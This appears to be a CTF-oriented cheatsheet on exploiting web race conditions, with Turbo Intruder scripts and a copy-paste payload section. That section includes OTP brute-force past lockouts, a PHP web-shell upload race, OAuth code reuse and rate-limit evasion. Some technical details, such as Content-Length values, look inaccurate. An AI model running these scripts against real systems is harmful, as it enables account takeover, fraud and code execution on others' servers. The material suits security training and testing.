# Race Conditions — Hard CTF Web Cheatsheet

> Two requests, one shared state, no lock. Send them so close together that both see "pre-change" state — exploit the window. CTF reality: pre-2023 = "send 30 in parallel and hope". Post-2023 = **single-packet attack** (HTTP/2) or **last-byte sync** (HTTP/1.1) — both reduce server-side jitter to <1ms, making "limit overrun" reliable. Optimize for accuracy of timing + identifying which step is racy.

---

## 0. The CTF mental model (read this first)

Every race-condition challenge has 5 walls:

1. **Stateful wall** — does an action read state, compute, then write? (Coupon usage count, balance, 2FA attempt counter, inventory, "already used" flag.) If yes → potentially racy.
2. **Lock wall** — is the read-modify-write protected? (DB transaction with `SELECT FOR UPDATE`, distributed Redis lock, app-level mutex.) Most CTF apps skip this. Bug is the absence of the lock.
3. **Window wall** — how *wide* is the race window? (μs-wide on a single-core in-memory hash → need single-packet attack. Seconds-wide on "validate → call API → write" → trivial.)
4. **Trigger wall** — can you fire N requests so they all hit the same window? (Network jitter, TLS handshake variance, load-balancer dispersion.)
5. **Impact wall** — what does winning the race buy you? (Double-spend, account dup, coupon multiply, 2FA bypass, file-delete-before-scan race, permission-change race.)

Easy CTF = wall 3 wide (sleep `setTimeout(500)` between check and write). Hard CTF = wall 3 narrow (<1ms) requiring single-packet attack.

### Signals it's a race condition challenge

- "Coupon code" / "gift card" / "promo" feature with usage-count enforcement.
- "Withdraw" / "transfer" / "redeem" / "refund" mechanics.
- Login lockout / 2FA attempt limits — anything counted before being checked.
- "Send X friend invites max" / rate-limited social actions.
- Email verification, password reset — single-use tokens.
- "Like" / "vote" / "react" — single-action-per-user.
- "Username already taken" check + write.
- File-upload that "scans, then saves, then deletes if bad".
- "First N users get the prize" challenges.
- App built on Node/Python/PHP without explicit DB locks.
- Challenge description hints at "concurrency", "atomicity", "double", "race".
- Behaviour where the *correct* answer to the challenge requires an impossible number of items / wins.

### Identification — quick probes

1. Find a "use-once" action (coupon, vote, redeem).
2. Use it normally → server returns "ok, used".
3. Try to use it again → server returns "already used".
4. **Now send 20 copies simultaneously** (Burp Repeater → "Send group in parallel single-packet attack" / Turbo Intruder).
5. If **multiple succeed** → race condition confirmed.

That's the entire detection methodology in 5 steps. Implement once, reuse forever.

---

## 1. Race-condition taxonomy

Knowing the *kind* of race tells you the right tool + technique.

### 1.1 TOCTOU — Time-of-Check vs Time-of-Use (classic)

```
1. Server checks: is balance >= 100?
2. (window)
3. Server deducts 100 + executes the transfer.
```

If two threads both pass step 1 before either reaches step 3, both deduct → over-withdrawal. The CTF classic.

### 1.2 Limit overrun — the "send N=2 of a 1-time action" class

```
1. Check counter < limit.
2. Increment counter.
3. Perform action.
```

Two requests race: both see `counter=0`, both increment to `1`, both perform action → counter ends at `1` but action ran twice. Most common in **2FA brute force** + **coupon multiple-redeem**.

### 1.3 Multi-endpoint race — "early but linked"

Two **different** endpoints share state. Example: `POST /users/me/enable-mfa` + `DELETE /users/me/mfa-secret` happening simultaneously — depending on ordering, one state combines features that shouldn't coexist.

Kettle calls these "**multi-endpoint races**". They're often easier to find because the chain is visible.

### 1.4 Single-endpoint single-state race

Two identical requests to the same endpoint racing the same DB row. Detected by limit-overrun probe (§0 step 4).

### 1.5 Hidden state race

The race is between a user request and a **background job** (scheduled, queued, webhook). You can't control the second actor — but you can time *your* request relative to known triggers.

Example: a cron job runs every 5 seconds. Send your write 4.9s after the previous tick → likely to race the next tick.

### 1.6 Filesystem race (server-side TOCTOU)

```
1. server saves your upload to /tmp/x
2. server runs AV scan on /tmp/x
3. server moves /tmp/x to /var/www/html/uploads/x.php
4. (if AV found bad: deletes; else: stays)
```

The race is between AV scan and move. Symbolic-link / file-swap during the window.

### 1.7 Token-reuse race

```
1. Server checks token T is unused (DB lookup)
2. Server uses T → marks used
```

Two requests with same T → both pass step 1, both use → token reused. Password-reset, magic-link, email-verify.

### 1.8 Permission-change race

```
1. Auth middleware runs (reads role from DB at request-start)
2. Long handler runs
3. Side action: another request changes role
```

If your role *changes* between middleware-eval and handler-action, weird stuff happens.

### 1.9 Connection-pool race

DB connection pool re-uses transactions. Crafted parallel requests may see uncommitted state from another transaction (READ UNCOMMITTED isolation bug).

---

## 2. Detection — universal probes

### 2.1 The 5-step universal test

1. Pick a candidate action (one-time / counted).
2. Perform it once normally.
3. Confirm it fails on second attempt.
4. **Reset state** (new coupon, new user, etc.) if needed.
5. Send **N copies in parallel** using single-packet attack (HTTP/2) or last-byte sync (HTTP/1.1).
   - Burp Repeater → group → "Send group in parallel".
   - Or Turbo Intruder script.

If >1 succeed → racy.

### 2.2 Burp Repeater "Send group in parallel"

In Burp 2023+:

1. Send request to Repeater.
2. Duplicate the tab N times (right-click → Duplicate; do it 20–30 times).
3. Group the tabs (right-click → "Create new group").
4. In the group menu → **"Send group (single-packet attack)"** if HTTP/2 available, or **"Send group in parallel (last-byte sync)"** for HTTP/1.1.
5. Watch responses.

This is the **modern default** technique. Drop Turbo Intruder unless you need >50 requests or scripted logic.

### 2.3 Turbo Intruder

When you need >50 concurrent requests or need to interleave different requests:

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=30,
        requestsPerConnection=100,
        pipeline=False,
        engine=Engine.BURP2,         # HTTP/2 single-packet
    )

    # 30 identical requests
    for i in range(30):
        engine.queue(target.req)

    # fire as a coordinated group
    engine.start()

def handleResponse(req, interesting):
    if req.status != 429:           # filter rate-limited
        table.add(req)
```

### 2.4 Last-byte sync (HTTP/1.1)

Server-side jitter dominates when packets arrive at different times. Last-byte sync fixes it:

- Pre-send each request **minus the final byte**.
- Buffer all on the wire (server waits for body).
- Send all final bytes in **one TCP packet**.

→ server starts processing all requests within μs. Old reliable Turbo Intruder engine (`engine=Engine.THREADED`) + `gate('race1')`.

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=1,
        requestsPerConnection=100,
        pipeline=False,
        engine=Engine.THREADED,
    )
    for i in range(30):
        engine.queue(target.req, gate='race1')
    engine.openGate('race1')
```

### 2.5 Single-packet attack (HTTP/2) — Kettle 2023

HTTP/2 multiplexes multiple requests over one TCP connection. If you send ~20–30 requests over a single HTTP/2 connection and finalize them all in one TCP packet, the server receives them simultaneously.

This eliminates *almost all* network jitter. Reliable for races down to **~100μs** windows.

Burp does this automatically in "Send group (single-packet attack)" since v2023.10. Turbo Intruder with `engine=Engine.BURP2` does it programmatically.

### 2.6 Connection warming

Server-side request processing has setup cost (DB connection check-out, in-process initialization). First request on a fresh connection is **slower** than subsequent — adding jitter that can defeat the race.

**Warm-up**: send a single dummy request, wait for response, *then* fire the parallel group. Now all races run on already-warm code paths.

```python
# pseudocode
engine.queue(warmup_req)
# wait
engine.queue(race_reqs, gate='r')
engine.openGate('r')
```

### 2.7 Detection-rate analysis

If you fire 30 requests and 1 succeeds → suspicious but not confirmed (could be normal usage allowance). Fire 30 again — if **multiple succeed each time**, confirmed racy.

Use a fresh resource each round (new coupon code, new user) so state doesn't carry over.

---

## 3. James Kettle — "Smashing the State Machine" (2023) cheat

The foundational modern paper. Memorize the rules:

### 3.1 Rule 1: Single-packet attack is the new minimum

HTTP/1.1 races below 1ms used to be impossible reliably. HTTP/2 single-packet attack lowers the floor to ~100μs.

→ **Always test races over HTTP/2 with single-packet attack first**.

### 3.2 Rule 2: Connection warming

Pre-warm before the race or the first request will have outlier latency.

### 3.3 Rule 3: Multi-endpoint races are everywhere

The bug isn't always "two identical requests to one endpoint". Often it's "request A to one endpoint + request B to another, both reading the same state". Kettle calls this the **multi-endpoint race**.

→ Look for **logically related** but **endpoint-different** actions: `add-to-cart` + `remove-discount`, `apply-promo` + `change-currency`, `enable-feature` + `delete-prerequisite`.

### 3.4 Rule 4: Hidden state matters

Many race wins use **invisible internal state** — fields you can't directly set, but that change between requests. The bug is reading the field at one point and using it at another.

### 3.5 Rule 5: Sub-state races

Even single endpoints have sub-states: parse → validate → DB lookup → compute → DB write. Two requests can race on **any pair** of those internal steps. The window between validate and write is often microseconds — single-packet attack required.

### 3.6 The Kettle methodology

For every potentially-stateful endpoint:

1. **Predict** what internal state-machine transitions exist.
2. **Map** which endpoints touch which states.
3. **Race** every pair / triple / N-tuple of state-touching endpoints.
4. **Measure** every status-code/body-length anomaly.

This is exhaustive but produces wins where intuition fails.

---

## 4. Common targets (by category)

### 4.1 Authentication

- **Login attempt counter** — race N login attempts past `MAX_ATTEMPTS`. Brute-force credentials past lockout.
- **2FA / MFA attempt counter** — same idea. 6-digit OTP = 1,000,000 candidates. Race 10,000 in parallel per round.
- **Password reset token** — generate one token, use it N times before "used" flag fires.
- **Email verification token** — same.
- **Magic-link** — single-use; race the use to verify two emails.

### 4.2 Payment

- **Withdraw / transfer** — race to over-withdraw (classic).
- **Refund / reverse** — race refund + new purchase.
- **Coupon redeem** — race to use same coupon N times.
- **Gift card balance** — race to spend balance N times.
- **Loyalty points** — race to multi-claim daily bonus.

### 4.3 Inventory

- **Last-item-in-stock** — race to buy more than available.
- **Limited-edition NFT / collectible** — race mint.
- **First-come-first-served seats** (concert/flight) — race to double-book.

### 4.4 Social

- **Like/follow/vote** — race to multi-cast vote.
- **Reaction count** — race to over-react.
- **Friend invites max** — race past the limit.
- **Tipping / donation** — race over-tip from finite balance.

### 4.5 Identity / username squat

- **"Username already taken" check** + write — race two registrations with same name.
- **Email address uniqueness** — same.
- **Subdomain claim** — race custom domain.

### 4.6 File operations

- **Upload → scan → delete (if bad)** — read the file in the window.
- **Replace symlink during processing** — TOCTOU file swap.
- **Image-resize crash race** — feed an image that resizes slowly while you read the original.

### 4.7 Permission / role

- **Promote-to-admin + immediate action** — race the action through with stale (elevated) permission cache.
- **Revoke-permission + last-second action** — last action while still permitted.

### 4.8 Token / session

- **Session-rotation race** — old session valid for window after rotation.
- **JWT-refresh race** — both old and new accepted briefly.
- **OAuth code redemption** — single-use code → race to redeem at both client and IDP.

### 4.9 Webhook / callback

- **Stripe-style payment webhook** retried — race the second webhook with state-change.
- **OAuth `state` validation** — race to reuse `state` across two providers.

---

## 5. Per-tool playbook

### 5.1 Burp Repeater "Send group in parallel" — fastest

Best for ≤30 requests, all identical or near-identical. **Default modern approach.**

1. Repeater tab.
2. Right-click → Duplicate (×20–30).
3. Right-click any of them → Create new group → add the others.
4. From group menu: **Send group (single-packet attack)** for HTTP/2, else **Send group in parallel (last-byte sync)**.

Each tab shows its own response. Sort by length to see anomalies.

### 5.2 Turbo Intruder — programmable

Use when you need:
- More than 30 requests.
- Different requests interleaved.
- Conditional logic (warm-up then race).
- Multiple races automated.

Key scripts in §10.

### 5.3 ffuf / hydra — wrong tool

ffuf is sequential; hydra is parallel but stateful. Neither reliably wins races. Don't use.

### 5.4 race-the-web (legacy)

Old race tool. Replaced by Burp Repeater single-packet attack.

### 5.5 cURL parallel (`curl --parallel`)

```bash
seq 30 | xargs -P30 -I{} curl -s -X POST https://target.com/redeem -d 'code=ABC123' &
```

Network jitter destroys reliability for sub-1s races. Useful only for >1s windows.

### 5.6 wrk / vegeta / hey

Load-testing tools. Wrong primitive for race-condition exploitation (uniform RPS, not coordinated bursts).

### 5.7 Python `requests` + threads

```python
import requests, concurrent.futures
def hit(): return requests.post(URL, cookies=COOKIES, json={"code":"ABC"})
with concurrent.futures.ThreadPoolExecutor(max_workers=30) as ex:
    results = [ex.submit(hit) for _ in range(30)]
print([r.result().text for r in results])
```

Only works for races >50ms. Below that, use Burp/Turbo.

---

## 6. HTTP/2 single-packet attack — the deep dive

### 6.1 Why it works

HTTP/2 multiplexes streams. The client builds N requests, each as a stream, and sends them in HTTP/2 frames. When all frames fit in a single TCP packet (within MTU), the server receives them as one atomic chunk → it processes them with maximum concurrency.

### 6.2 What it requires

- Server speaks HTTP/2.
- Frames fit in ~1500 bytes after compression (HPACK). ~20–30 small requests fit.
- TLS — needed for HTTP/2 on most modern setups (h2 over TLS via ALPN).

### 6.3 When it fails

- HTTP/1.1 only servers — fall back to last-byte sync.
- Per-IP throttle / rate limit — Burp's outbound connection is bursted; rate limit kicks in BEFORE race window opens. Add cooling delay between race rounds.
- Server uses TLS 1.3 with 0-RTT — early data may bypass single-packet window. (Rare in CTF.)
- Reverse proxy that buffers + re-serializes — destroys the burst (e.g., aggressive Nginx in front of Node). Workaround: target the raw application port if exposed.

### 6.4 Verifying

After race, look at `Date:` headers (millisecond precision sometimes leaked) or correlation IDs to confirm they ran within μs of each other. If they're spread across 100ms+, your race didn't fire — debug.

---

## 7. Last-byte sync (HTTP/1.1) — when H2 unavailable

### 7.1 The trick

For each request, withhold the **final byte** of the body. Server is in "waiting for end of body" state and won't process until it arrives.

Send all final bytes in one TCP packet. Server unfreezes them all at once.

### 7.2 Turbo Intruder pattern

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=30,
        requestsPerConnection=1,
        pipeline=False,
        engine=Engine.THREADED,
    )
    for i in range(30):
        engine.queue(target.req, gate='race1')
    engine.openGate('race1')
```

The "gate" pattern: queue requests in held state, then release the gate to send final bytes.

### 7.3 Requirements

- Body has at least 1 byte (POST/PUT).
- No Content-Length=0 GET (no body to withhold).
- Server doesn't close idle TCP connections too aggressively.

---

## 8. Decision tree — what to try first

```
Found a state-changing action?
├─ NO → not race condition territory.
└─ YES → can you create the precondition twice fresh? (new coupon, new user, ...)
         ↓
         Send 30 in parallel (Burp single-packet attack)
         ↓
         Multiple succeed? → CONFIRMED RACE. Pick payload (§4 category).
         ↓
         Only one succeeds? → maybe locked. Try:
           - Increase parallelism (50+ via Turbo Intruder)
           - Connection warming + last-byte sync
           - Try a multi-endpoint pair: action A + related-action B
           - Try with HTTP/1.1 to confirm single-packet attack is causing the difference
         ↓
         Still no race? → consider TOCTOU at filesystem level (§1.6)
                          or hidden-state race against scheduled background job (§1.5)
                          or permission-change race (§1.8)
```

---

## 9. Per-class exploit patterns

### 9.1 Limit overrun (1→N)

Goal: convert "use once" → "use N times".

```python
# Burp Repeater
1. Get a fresh coupon code.
2. Duplicate request 30×.
3. Group → Send group (single-packet attack).
4. Count 200 OK responses.
```

If 5 succeed → coupon worth 5× face value. Repeat with infinite supply of fresh coupons.

### 9.2 2FA brute force (with rate-limit bypass)

If the app counts failed 2FA attempts per session, race many guesses BEFORE the counter check + increment:

```
# Send 1000 different OTP guesses in parallel (in batches of 30 via single-packet)
for batch in batches_of_30(otp_candidates):
    send_group_in_parallel(batch)
```

One of them may succeed before the lockout kicks in.

### 9.3 Email verification token reuse

```
1. Trigger a password reset → token T.
2. Race 30 requests using T to verify two attacker-controlled emails simultaneously.
3. If both verify → bug.
```

### 9.4 Withdrawal over-spend (TOCTOU)

```
Balance: $100.
Race 5 × "withdraw $100" requests.
If multiple succeed → balance ends negative → exploit confirmed.
```

### 9.5 Multi-endpoint race (Kettle)

Two endpoints touching shared state:

```
# Endpoint A: applyCoupon
# Endpoint B: removeFromCart
# Race them: if A reads "still in cart" but B has already removed,
# coupon applies to nothing, but discount credits to user.
```

Use Turbo Intruder to interleave 2 different requests.

### 9.6 Filesystem TOCTOU

```
1. Upload x.php (PHP content).
2. While server is scanning + before delete:
3. Request /uploads/x.php in a tight loop.
```

Race the fetch against the delete. Python:

```python
import requests, threading
def upload(): requests.post(URL, files={'f':('x.php','<?php phpinfo();?>')})
def fetch():
    while True:
        r = requests.get('https://target/uploads/x.php')
        if 'PHP Version' in r.text: print('WIN'); break

threading.Thread(target=fetch).start()
upload()
```

### 9.7 Username squat

```
Race 30 registration attempts with username "admin" or "victim_handle".
If multiple succeed → multiple accounts with same display name → impersonation.
```

### 9.8 Token-rotation race

```
Race: refresh-token request + use-old-token request.
If both succeed → old + new both valid → effectively reuse.
```

### 9.9 Permission change race

```
Race: admin "revoke permission" + your "do privileged action".
If your action lands while still permitted → done.
```

### 9.10 Webhook race (Stripe-style)

```
Race: real webhook + replay of webhook (same idempotency key).
If both processed → double-credit.
```

---

## 10. Turbo Intruder recipes

### 10.1 Basic single-packet race (HTTP/2)

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=1,
        requestsPerConnection=30,
        pipeline=False,
        engine=Engine.BURP2,
    )
    for i in range(30):
        engine.queue(target.req)
    engine.start()

def handleResponse(req, interesting):
    table.add(req)
```

### 10.2 Last-byte sync (HTTP/1.1)

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=30,
        requestsPerConnection=1,
        pipeline=False,
        engine=Engine.THREADED,
    )
    for i in range(30):
        engine.queue(target.req, gate='race1')
    engine.openGate('race1')

def handleResponse(req, interesting):
    table.add(req)
```

### 10.3 Connection warming + race

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=1,
        requestsPerConnection=100,
        pipeline=False,
        engine=Engine.BURP2,
    )
    # warm-up
    engine.queue(target.req, gate='warm')
    engine.openGate('warm')
    # ... let warm fly first ...
    # race batch
    for i in range(30):
        engine.queue(target.req, gate='race')
    engine.openGate('race')
```

### 10.4 Multi-endpoint race

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=2,
        requestsPerConnection=15,
        pipeline=False,
        engine=Engine.BURP2,
    )
    # Two different requests interleaved
    req_a = '''POST /apply-coupon HTTP/2
Host: target.com
Cookie: session=...

code=XYZ'''
    req_b = '''POST /remove-item HTTP/2
Host: target.com
Cookie: session=...

itemId=1'''
    for i in range(15):
        engine.queue(req_a)
        engine.queue(req_b)
    engine.start()
```

### 10.5 OTP brute-force race

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=1,
        requestsPerConnection=1000,
        pipeline=False,
        engine=Engine.BURP2,
    )
    for code in range(1000000):
        req = target.req.replace('CODEPLACEHOLDER', f'{code:06}')
        engine.queue(req)
    engine.start()

def handleResponse(req, interesting):
    if 'success' in req.response:
        table.add(req)
```

### 10.6 Filter rate-limit responses

```python
def handleResponse(req, interesting):
    if req.status not in [429]:        # ignore rate-limit
        if req.status == 200:           # success
            table.add(req)
```

---

## 11. Recent hard-CTF race-condition archetypes (2023–2026)

What "hard race" looks like in modern HTB / DiceCTF / SekaiCTF / N1CTF / 0CTF / Real-World CTF:

1. **Coupon multi-redeem** via single-packet attack — classic warm-up challenge.
2. **2FA OTP brute** by racing 1M codes in batches of 30 via single-packet — solves "10-attempt" lockouts.
3. **Withdrawal over-spend** — 5 parallel withdraw requests, balance goes negative.
4. **Multi-endpoint state confusion**: `enable-2FA` + `delete-recovery-codes` → MFA bypass.
5. **Email verification token reused** across two emails.
6. **Password reset token used while still being generated** — challenge has a 1-ms window between token-gen and DB-write.
7. **File-upload TOCTOU**: upload `.php`, AV scans for 200ms, fetch URL during scan.
8. **Promote-to-admin during in-flight action** — middleware reads "user role" once at start; long-running handler executes admin action.
9. **Webhook replay** with same idempotency key — Stripe-style double-credit.
10. **OAuth code redemption** — race code at IDP vs client → both get tokens.
11. **JWT refresh race** — old + new tokens both accepted in 100ms window.
12. **Username squat** — race two registrations for "admin".
13. **Inventory over-purchase** — 5 last-item buys race past inventory=1.
14. **Vote stuffing** — race 30 votes from same account → all count.
15. **Like inflation** — same.
16. **CSRF + race** — combine cross-origin POST with parallel server-side state change.
17. **Race + IDOR**: in the brief permission grant, an IDOR endpoint becomes accessible.
18. **PoW bypass via race** — proof-of-work check + use of pow result; race the use against the check.
19. **GraphQL alias race** (vs alias-batch §8 in graphql.md) — race writes that the same user shouldn't have.
20. **Discord-style nonce reuse** — message-with-nonce de-dup; race two messages with same nonce, both deliver.
21. **WebSocket subscription race** — subscribe-then-cancel race leaking events to wrong subscriber.
22. **Microservices sync race** — service A commits, service B reads pre-commit state in <1ms.
23. **Tx isolation level read-uncommitted** — racy SELECT sees in-flight INSERT.
24. **Race against scheduled job** — submit input 4.9s after a 5s cron tick → forced concurrency.
25. **Single-packet against rate-limited login** — credentials brute-force past per-IP throttle.

---

## 12. Tools

| Tool                       | Use                                                                  |
|----------------------------|----------------------------------------------------------------------|
| **Burp Repeater (≥2023.10)** | "Send group in parallel (single-packet attack)" — **the new default** |
| **Turbo Intruder**         | Programmable engine; gate + warm-up + multi-endpoint                 |
| **race-the-web** (legacy)  | Pre-Kettle tool; mostly obsolete.                                    |
| **race-condition-checker** | Newer hosted tools — try after Burp fails.                           |
| **httpx + pdtm**           | Bulk one-shot race attempts.                                          |
| **Python requests + threads** | For >50ms windows, simplest.                                       |
| **curl --parallel**        | Same. >1s windows only.                                              |
| **netcat / openssl s_client** | Raw socket experiments.                                            |
| **wireshark / mitmproxy**  | Verify single-packet attack actually fired (look at TCP frame count). |
| **Burp Comparer**          | Diff successful vs failed race responses.                             |

### 12.1 Single-packet visualization

```bash
# Watch outbound packets while Burp sends the race
sudo tcpdump -i any -n -A 'host target.com and tcp[((tcp[12]&0xf0)>>2):4] = 0x47455420'
```

You should see ~20–30 HTTP frames in a single TCP packet for single-packet attack to work.

---

## 13. Defense → bypass quick map

| Defense                                            | Bypass                                                |
|----------------------------------------------------|-------------------------------------------------------|
| DB transaction without `SELECT FOR UPDATE`         | Race wide-open                                        |
| `SELECT FOR UPDATE` correctly                      | Hard stop                                             |
| Distributed Redis lock (Redlock)                   | Hard if implemented; sometimes wrong TTL → race       |
| In-memory mutex (Node)                             | Single-process safe; cluster setups have one mutex per worker → race across workers |
| Optimistic concurrency (`version` column)          | Single retry — race becomes 1 update + 1 conflict → 1 success only |
| Idempotency key required                            | Race two requests with **same** idempotency key — may both process if key check is also racy |
| Rate limit per-IP                                   | Race fits inside one window; or use distributed IPs   |
| Rate limit per-user                                 | Same — race fits inside window                        |
| Per-request nonce                                   | Race same nonce; check + use racy                     |
| Single-thread Node                                  | Multi-instance / cluster racy across instances       |
| `unique` DB constraint                              | Race: one INSERT wins, others 500. But unwinding logic may still run → side effects |
| CAPTCHA on action                                   | Solve once + race — captcha typically checked once    |
| Email confirmation cooldown                         | Race within first request's transaction              |

---

## 14. Payload library (copy-paste)

### 14.1 Burp Repeater group request (coupon)

```http
POST /api/redeem HTTP/2
Host: target.com
Cookie: session=ABC
Content-Type: application/json
Content-Length: 24

{"code":"FREESTUFF"}
```

Duplicate 30 times in Repeater → group → Send group (single-packet attack).

### 14.2 Burp Repeater group request (2FA OTP)

```http
POST /api/verify-otp HTTP/2
Host: target.com
Cookie: session=ABC
Content-Type: application/json
Content-Length: 18

{"code":"000000"}
```

Duplicate 30 times, edit each tab to a different OTP guess, send group.

For full brute use Turbo Intruder (§10.5).

### 14.3 Withdrawal race

```http
POST /api/withdraw HTTP/2
Host: target.com
Cookie: session=ABC
Content-Type: application/json
Content-Length: 22

{"amount":100}
```

Duplicate 5 times → send group → check balance.

### 14.4 Multi-endpoint Turbo Intruder (apply-coupon + remove-item)

(See §10.4.)

### 14.5 Filesystem TOCTOU Python

```python
import requests, threading
def up():
    requests.post(URL, files={'f':('x.php','<?php system($_GET[0]);?>')})
def get():
    while True:
        r = requests.get('https://target/uploads/x.php?0=id')
        if 'uid=' in r.text: print('WIN', r.text); break

threading.Thread(target=get).start()
up()
```

### 14.6 OAuth code race

```python
import requests, threading
code = 'OAUTH_CODE_HERE'
def redeem():
    r = requests.post('https://idp/oauth/token', data={
        'grant_type': 'authorization_code',
        'code': code,
        'client_id': 'CLIENT',
        'redirect_uri': 'http://atk',
    })
    print(r.json())

threads = [threading.Thread(target=redeem) for _ in range(10)]
for t in threads: t.start()
for t in threads: t.join()
```

### 14.7 Username squat

```python
import requests, concurrent.futures
def register(uname):
    return requests.post(URL+'/register', json={'username':uname,'email':f'a{uname}@x.com','password':'pw'}).status_code

with concurrent.futures.ThreadPoolExecutor(max_workers=30) as ex:
    results = [ex.submit(register, 'admin') for _ in range(30)]
print([r.result() for r in results])
```

### 14.8 Last-byte-sync raw socket (educational)

```python
import socket, ssl, threading, time

REQ = b'''POST /redeem HTTP/1.1\r
Host: target.com\r
Cookie: session=ABC\r
Content-Type: application/json\r
Content-Length: 24\r
\r
{"code":"FREESTUFF"}'''

# Split: send all but last byte; release final byte simultaneously
prefix = REQ[:-1]
final = REQ[-1:]

sockets = []
for _ in range(30):
    s = socket.create_connection(('target.com', 443))
    s = ssl.create_default_context().wrap_socket(s, server_hostname='target.com')
    s.send(prefix)
    sockets.append(s)

# Release synchronously
for s in sockets:
    s.send(final)

time.sleep(2)
for s in sockets:
    print(s.recv(4096))
```

### 14.9 Race for "first N free"

```python
import requests, concurrent.futures
def claim(): return requests.post(URL+'/claim-prize', cookies=COOKIES).status_code
with concurrent.futures.ThreadPoolExecutor(max_workers=50) as ex:
    print([f.result() for f in [ex.submit(claim) for _ in range(50)]])
```

### 14.10 Detecting if HTTP/2 is supported

```bash
curl -I --http2 https://target.com 2>&1 | grep -i "HTTP/2"
```

If HTTP/2 supported → single-packet attack available.

### 14.11 Single-packet attack manual via raw TCP (advanced)

```python
import socket, ssl, h2.connection, h2.events, h2.config

ctx = ssl.create_default_context()
ctx.set_alpn_protocols(['h2'])
sock = socket.create_connection(('target.com',443))
ssock = ctx.wrap_socket(sock, server_hostname='target.com')

cfg = h2.config.H2Configuration(client_side=True)
conn = h2.connection.H2Connection(config=cfg)
conn.initiate_connection()
ssock.sendall(conn.data_to_send())

# build 30 streams without flushing
for i in range(30):
    sid = conn.get_next_available_stream_id()
    conn.send_headers(sid, [
        (':method','POST'), (':path','/redeem'), (':authority','target.com'),
        (':scheme','https'), ('cookie','session=ABC'),
        ('content-type','application/json'), ('content-length','24'),
    ], end_stream=False)

# now send body for each — last byte withheld
# (full implementation in Turbo Intruder source)

# Flush all at once
ssock.sendall(conn.data_to_send())
```

(This is what Burp does under the hood. Use Burp instead — much easier.)

---

## 15. Pre-attack recon checklist (every challenge)

1. **List every state-changing endpoint** (anything with POST/PUT/PATCH/DELETE that affects shared state).
2. **For each, identify the precondition** (counter, balance, "already used" flag, role).
3. **Identify whether the action is recoverable** — can you create a fresh precondition (new coupon, new account) for repeated tests?
4. **Identify HTTP version** — `curl --http2 -I` to confirm.
5. **Set up Burp with the group of duplicates ready**.
6. **Warm the server**: send a few normal requests first to prime connection pool / DB.
7. **Run §0 step 4** universal probe — send 30 in parallel.
8. **If >1 succeed**: confirmed. Pick category (§4).
9. **If not**: try multi-endpoint pair (§3.3) before giving up.
10. **For TOCTOU file races**: identify the staging directory, fetch in tight loop.
11. **For background-job races**: identify the cron/queue trigger interval and time your submission.
12. **Document the exact request that wins** — sometimes the race needs to be re-run multiple times.

---

## 16. One-request fingerprint spray

A single Burp "send group in parallel" against any candidate endpoint with a known-one-shot resource (coupon "FRESHCODE") tells you in 1 click:

- Did the server return `200 OK` more than once?
- Did the side-effect (balance, count) update more than once?

If YES on either → racy. If NO on both → either properly locked OR the race window is sub-100μs.

For sub-100μs windows: try **last-byte sync over HTTP/1.1 with 50+ requests**. If still NO → probably actually locked.

---

## 17. Common gotchas & one-liners

- **You need a fresh precondition each test**. After a race confirms the bug, the resource is consumed. Reset before retesting.
- **"Send group in parallel" in Burp ≥2023.10** is the default. Drop pre-2023 muscle memory.
- **Server-side jitter** can be **larger than network jitter** for some apps. Connection warming helps.
- **Rate limits often hit before the race fires** — burst patterns trigger WAF before requests reach app. Slow the burst rate or distribute IPs (CTF often allows this).
- **HTTP/2 streams over TLS only** in practice — no h2c (cleartext) in browsers/proxies. Burp handles ALPN.
- **Some races need >30 requests** — Turbo Intruder for 50+.
- **Responses come back out-of-order** when racing — don't assume index N is the Nth request's response.
- **The "1 succeeds, rest fail" pattern** is sometimes a successful race — one request consumed the limit, the rest got rejected, but the side effect (e.g., counter went from 0 to 1) was wrong (should have been 0 from a different angle).
- **Multi-endpoint races** require careful inspection of business logic. Read source if available.
- **Cluster apps** (PM2/cluster mode): the race is **across workers** — each worker has its own in-process state. Don't trust "I'm sending to same worker" sticky-cookie logic; the lock check might still race against another worker.
- **Idempotency keys** can be a defense — but if the **key check + use** isn't atomic, it's racy too.
- **`SELECT FOR UPDATE`** only works inside a single transaction. If the app reads outside the tx and writes inside → races.
- **Read-uncommitted isolation level** lets you see in-flight writes from other transactions → exotic race.
- For 2FA brute, **the lockout counter check** must be in the same DB transaction as the OTP check. Often it isn't → race past lockout.
- **Always use Burp single-packet attack first** — it's the cheapest test. Only escalate to Turbo Intruder or raw sockets if it fails.
- **CTF time pressure**: if the race doesn't fire in 5 tries → switch to a different bug class. Don't burn 30 minutes on a single race that may be properly locked.
- **For long-running races against cron**: synchronize your request to the cron schedule. Bash: `while sleep 0.1; do date; done` to find tick boundaries.
- **The classic "limit overrun" win** is sending exactly `limit+1` requests in parallel — both succeed → side effect = limit+1 actions. Don't send 100 — too noisy, may trigger logs.
- **Race wins are reproducible-only-sometimes** — server jitter varies. If you race + see 1 hit out of 30, race **again** — if you reproduce → confirmed.

---

## 18. Sources / further reading (keep offline)

- **James Kettle, "Smashing the State Machine: The True Potential of Web Race Conditions"** (BHUSA 2023) — **THE foundational modern paper**. Read first.
- **PortSwigger Web Security Academy — Race Conditions** (5 labs, all single-packet attack).
- **PortSwigger blog "Browser-Powered Desync Attacks"** — adjacent.
- **PortSwigger Top 10 Web Hacking Techniques** — race conditions wins yearly.
- **HackTricks /pentesting-web/race-condition**.
- **PayloadsAllTheThings/Race Condition**.
- **Burp Suite documentation — "Send group in parallel"**.
- **Turbo Intruder GitHub** (`PortSwigger/turbo-intruder`) — engine + sample scripts.
- **Race condition CVE history** — Linux kernel CVE-2016-5195 "Dirty COW" (filesystem TOCTOU), etc.
- **HackerOne disclosed reports** — search "race condition", "TOCTOU". Pay attention to Stripe, Shopify, GitLab, Coinbase disclosures.
- **CTFTime archives** — search "race", "TOCTOU".
